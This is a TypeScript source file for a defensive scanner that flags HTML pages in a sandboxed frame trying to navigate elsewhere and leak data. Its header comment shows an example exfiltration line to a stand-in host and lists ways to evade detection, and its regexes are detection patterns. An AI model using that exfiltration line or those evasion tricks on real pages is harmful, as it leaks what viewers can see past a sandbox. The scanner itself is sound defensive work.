/**
 * Where a stored HTML page tries to SEND ITS FRAME (or a new window) to
 * another address, read from its source: the ADVISORY half of finding
 * 24f75df1 (founder, 8 Dec 2026). A page runs in a sandboxed frame with a CSP
 * that blocks every network load, but the CSP has no navigation directive
 * and the sandbox (`allow-scripts`) does not stop a frame from navigating
 * ITSELF: `location = "https://x/?d=" + whatTheViewerCanSee` carries what the
 * page read out in the URL. `diagnoseHtmlPage` turns each kind found here
 * into a warning on the author's receipt and the page's diagnostics. It never
 * refuses: a page may have an honest reason, and refusing on a regex would
 * teach authors to hide the call.
 *
 * NOT A FENCE. Static detection is easy to evade (`self["loca"+"tion"]`,
 * `Reflect.set`, an `eval`, a URL built in a variable, `formaction` on a
 * button, a link the reader is tricked into clicking). The real fence is the
 * host's: the frame-src / navigation CSP of the frame host (the CSP lane of
 * the same finding) and the explicit declared reads every new page now stores
 * (`createHtmlPage`: a page that declares none reads nothing). This scan only
 * says out loud what an honest or careless author wrote.
 *
 * What it finds (each its own kind, counted, first offset kept):
 *   - `location`: an assignment to `location` or `location.href` (or its
 *     `search`, `pathname`, `host`, `hostname`, `protocol`, `port`), whoever
 *     owns it (`window.`, `document.`, `top.`, `parent.`, `self.`), and
 *     `location.assign(…)` / `location.replace(…)`. Not `==` / `===` / `=>`,
 *     not `location.hash` (same page), not `location.reload()`. A local
 *     variable named `location` is named too (it reads the same).
 *   - `meta-refresh`: `<meta http-equiv="refresh">`.
 *   - `window-open`: `window.open(…)` (or `self.` / `top.` / `parent.` /
 *     `globalThis.`). A bare `open(…)` is not matched (too many other
 *     `open` functions, `window.synap.open` among them).
 *   - `top-target`: an `<a>` or `<base>` with `target="_top"` or `"_parent"`.
 *   - `external-form`: a `<form>` whose `action` is an absolute or
 *     protocol-relative URL (`https://…`, `//…`): submitted (by a script or a
 *     click), it posts its fields there.
 * HTML comments are not skipped: a commented-out redirect is still named.
 *
 * LINEAR IN THE SOURCE (the rule of `network-loads.ts`, which this mirrors):
 * it runs on the request thread on pages of up to 2 MB. Tags are walked with
 * `indexOf`, a tag's end is searched once and the walk resumes after it (so
 * no character is read by two tags), and no regex puts two quantifiers over
 * the same characters.
 */

export type FrameNavigationKind =
  "location" | "meta-refresh" | "window-open" | "top-target" | "external-form";

export interface FrameNavigation {
  kind: FrameNavigationKind;
  /** Offset of the first occurrence in the source. */
  index: number;
  /** How many times the source does it. */
  count: number;
}

/** The order kinds are reported in. */
const KINDS: readonly FrameNavigationKind[] = [
  "location",
  "meta-refresh",
  "window-open",
  "top-target",
  "external-form",
];

const LOCATION_ASSIGN =
  /\blocation(?:\.(?:href|search|pathname|host|hostname|protocol|port))?\s*=(?![=>])/g;
const LOCATION_CALL = /\blocation\.(?:assign|replace)\s*\(/g;
const WINDOW_OPEN = /\b(?:window|self|top|parent|globalThis)\.open\s*\(/g;
const META_REFRESH = /\bhttp-equiv\s*=\s*["']?refresh\b/;
const TOP_TARGET = /\btarget\s*=\s*["']?_(?:top|parent)\b/;
const EXTERNAL_ACTION = /\baction\s*=\s*["']?(?:https?:)?\/\//;

/** ASCII lower case, same length as the source (offsets stay valid). */
function asciiLower(text: string): string {
  return text.replace(/[A-Z]+/g, (s) => s.toLowerCase());
}

/**
 * The opening tags named `name` (already lower case), each as its offset and
 * its text up to its `>`. A tag with no `>` after it ends the walk. The walk
 * resumes after each tag's `>`, so opens that share one `>` (`<meta <meta …>`)
 * are one tag and no character is read twice. Each tag name is walked on its
 * own, so a `<a …>` written inside another tag's attribute is still read.
 */
function* openingTags(
  lower: string,
  name: string
): Generator<{ index: number; text: string }> {
  const open = `<${name}`;
  let from = 0;
  for (;;) {
    const i = lower.indexOf(open, from);
    if (i < 0) return;
    const after = lower.charCodeAt(i + open.length);
    // `<a ` / `<a>` / `<a/`, never `<abbr` or `<area`.
    const isTag =
      after === 0x20 || // space
      after === 0x09 || // tab
      after === 0x0a || // newline
      after === 0x0d || // carriage return
      after === 0x0c || // form feed
      after === 0x2f || // "/"
      after === 0x3e; // ">"
    if (!isTag) {
      from = i + open.length;
      continue;
    }
    const end = lower.indexOf(">", i);
    if (end < 0) return;
    yield { index: i, text: lower.slice(i, end + 1) };
    from = end + 1;
  }
}

/** Every navigation the source spells, one entry per kind, in `KINDS` order. */
export function frameNavigations(html: string): FrameNavigation[] {
  const found = new Map<FrameNavigationKind, FrameNavigation>();
  const note = (kind: FrameNavigationKind, index: number) => {
    const seen = found.get(kind);
    if (seen) seen.count += 1;
    else found.set(kind, { kind, index, count: 1 });
  };

  // Script: JavaScript is case-sensitive, so the source as written.
  const locations: number[] = [];
  for (const m of html.matchAll(LOCATION_ASSIGN)) locations.push(m.index!);
  for (const m of html.matchAll(LOCATION_CALL)) locations.push(m.index!);
  for (const at of locations.sort((a, b) => a - b)) note("location", at);
  for (const m of html.matchAll(WINDOW_OPEN)) note("window-open", m.index!);

  // Markup: tag and attribute names are not case-sensitive.
  const lower = asciiLower(html);
  for (const tag of openingTags(lower, "meta")) {
    if (META_REFRESH.test(tag.text)) note("meta-refresh", tag.index);
  }
  const targets: number[] = [];
  for (const name of ["a", "base"]) {
    for (const tag of openingTags(lower, name)) {
      if (TOP_TARGET.test(tag.text)) targets.push(tag.index);
    }
  }
  for (const at of targets.sort((a, b) => a - b)) note("top-target", at);
  for (const tag of openingTags(lower, "form")) {
    if (EXTERNAL_ACTION.test(tag.text)) note("external-form", tag.index);
  }

  return KINDS.flatMap((kind) => {
    const hit = found.get(kind);
    return hit ? [hit] : [];
  });
}
